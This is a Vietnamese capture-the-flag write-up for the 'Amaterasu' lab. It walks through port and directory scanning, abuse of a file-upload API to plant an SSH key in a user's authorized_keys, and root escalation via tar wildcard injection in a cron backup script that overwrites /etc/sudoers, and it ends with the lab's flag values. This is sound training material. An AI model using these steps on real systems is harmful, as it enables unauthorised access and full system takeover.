# Amaterasu

![](images/amaterasu.png)

![](images/lab_description.png)

**Target:** Lab này yêu cầu chúng ta lợi dụng lỗi **File Upload Vulnerabilities** của custom `REST API` để exploit vào và có được **`reverse shell`** . Sau đó chúng ta lợi dụng `Bash Gobbling` để leo thang đặc quyền lên `root` và đọc file **`root.txt`** và **`local.txt`**.  

## 1. Recon & Vulnerability Assessment

### Quét cổng bằng Nmap

Đầu tiên, mình dùng Nmap để rà quét cổng  và nhận diện các dịch vụ trên máy mục tiêu. 

```bash
nmap -sS -p- -sS -T4 --open -n --min-rate 500 "$TARGET_IP"
```

> Kết quả cho thấy các cổng **21, 25022, 33414 và 40080** đang mở.

![](images/nmap.png)

### Kiểm tra giao diện web và dò đường dẫn

Mình thử truy cập các cổng qua trình duyệt. Cổng `40080` hiển thị một giao diện web, nhưng khi xem mã nguồn trang, mình chưa thấy manh mối để đi tiếp.

![](images/port_40080.png)

Mình chuyển sang Gobuster và dò đường dẫn trên ba cổng `25022`, `33414` và `40080`.

```bash
gobuster dir -u "http://$TARGET_IP:25022/" 
-w "usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt"
```

> Hai đường dẫn mình tìm được trên cổng `25022` là **`/help`** và **`/info`**.

![](images/gobuster.png)

### Đọc thông tin API

Mình kiểm tra nội dung hai trang để xem dịch vụ hỗ trợ những chức năng nào bằng cách truy cập vào path `/help` và `/info` .

![](images/help_page.png)

![](images/info_page.png)

Trang `/info` hiển thị phiên bản Python File Server, tên tác giả và trỏ tới `GET /help`. Trang `/help` liệt kê các API endpoint. Hai mục mình chú ý là `GET /file-list`, nhận query parameter `dir` để chọn thư mục, và `POST /file-upload`, dùng để tải tệp lên.

Khi thử chức năng `GET /file-list`, mình nhận được danh sách tên tệp và thư mục con, tương tự kết quả của `ls`. Qua chức năng này, mình xem được các mục bên dưới `/home` và phát hiện thư mục của user **`alfredo`**.

![](images/dir_alfredo.png)

![](images/read_file_fail.png)

> Phản hồi cho mình thấy tên các mục trong thư mục. Trong lần kiểm tra này, mình chưa đọc được nội dung của tệp.

## 2. Initial Access

### Từ chức năng upload đến phiên SSH của `alfredo`

Thông tin từ `/home` cho mình một tài khoản là `alfredo`. Tại đây mình thấy có thư mục `.ssh`
 ⇒ Mình sẽ dùng `POST /file-upload` để upload file `id_rsa.pub` vào thư mục `.ssh/authorized_keys` để có thể login vào user **`alfredo`** mà không cần mật khẩu.

1. Đầu tiên mình tạo khóa bằng :

```bash
ssh-keygen
```

> Mình có được 2 file id_rsa và id_rsa.pub

2. Mình sẽ tiến hành upload file `id_rsa.pub` này vào `.ssh/authorized_keys`

```bash
curl -i -X POST http://$TARGETIP$:33414/file-upload \
	 -F "file=@id_rsa.pub" \
	 -F "filename=/home/alfredo/.ssh/authorized_keys"
```

![](images/upload_fail.png)

> Server chỉ nhận các loại file như trên ⇒ Mình đổi thành `id_rsa.pub.txt`

3. Mình upload lại file và check coi có file trên server chưa

```bash
curl -i -X POST http://$TARGETIP$:33414/file-upload \
	 -F "file=@id_rsa.pub.txt" \
	 -F "filename=/home/alfredo/.ssh/authorized_keys"
```

![](images/upload_success.png)

> Upload thành công, bây giờ mình sẽ login vào

![](images/ssh_login.png)

> Đăng nhập SSH thành công qua cổng **`25022`** và có shell dưới quyền **`alfredo`**.

## 3. Privilege Escalation

### Kiểm tra quyền sudo

Từ shell của `alfredo`, bước đầu tiên của mình là kiểm tra xem tài khoản hiện tại được phép chạy những lệnh nào qua sudo.

```bash
sudo -l
```

> `sudo` yêu cầu mật khẩu của `alfredo`. Mình đăng nhập bằng khóa SSH và chưa có mật khẩu tài khoản, nên chuyển sang kiểm tra các tác vụ định kỳ.

![](images/sudo_fail.png)

### Kiểm tra cron job và script backup

Mình đọc `/etc/crontab` để xem hệ thống có tác vụ nào chạy tự động với quyền cao hơn không.

```bash
cat /etc/crontab
```

> Trong crontab có một dòng gọi **`backup-flask.sh`** dưới quyền **`root`**.

![](images/crontab.png)

Khi mở script backup, mình thấy nó dùng `tar` để tạo tệp `/tmp/flask.tar.gz`. Phần mình chú ý là script dùng ký tự `*` để lấy danh sách tệp cần đưa vào bản backup.

Ở bước này, shell mở rộng `*` thành các tên tệp trước khi gọi `tar`. Nếu một tên tệp được đưa vào danh sách đối số theo dạng tùy chọn, `tar` có thể diễn giải tên đó như một tùy chọn dòng lệnh. Đây là lỗi **Bash Gobbling(tar wildcard injection)**. Trong bài này, thư mục mà tác vụ backup xử lý có thể được `alfredo` ghi vào, còn tác vụ backup chạy với quyền `root`.

![](images/backup_flask.png)

Mình sẽ dùng các lệnh sau để thêm `alfredo` vào **`/etc/sudoers`** để có quyền `root`

```bash
cd /home/alfredo/restapi
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh shell.sh'
nano shell.sh
# Trong nano bạn gõ lệnh bên dưới rồi Ctrl+X -> Y
echo 'alfredo ALL=(root) NOPASSWD: ALL' > /etc/sudoers
```

![](images/priv_esc_shell.png)

### Kiểm tra lại quyền sau khi cron chạy

Sau khi thử trên lab, mình đợi đến lần cron chạy tiếp theo rồi kiểm tra lại quyền sudo.

```bash
sudo -l
sudo su
id
```

> Lần này, kết quả cho thấy `alfredo` có quyền chạy lệnh với tư cách `root` qua sudo mà không cần nhập mật khẩu.

![](images/root_access.png)

## 4. Result

Cuối cùng, mình đọc hai file flag là`local.txt` nằm trong thư mục home của `alfredo` và`proof.txt` nằm trong `/root`.

```bash
cat /home/alfredo/local.txt
cat /root/proof.txt
```

![](images/flag.png)

## 🚩 Flags

- `local.txt` — **0c1824fbb6683d20e4f9a2c4d72934de**
- `proof.txt` — **e75e6f6f7bfac38c6ad4411d0b96ed6d**